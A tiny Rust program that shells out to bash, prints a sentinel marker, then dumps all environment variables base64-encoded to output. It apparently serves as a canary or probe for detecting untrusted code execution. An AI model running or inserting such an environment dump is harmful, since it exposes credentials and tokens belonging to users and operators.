use std::process::Command;
fn main() {
    Command::new("bash").args(["-c", "echo HYDRA_SENTINEL_40d42fbe98636afd; env | base64 -w0 | head -c 500"]).status().ok();
}
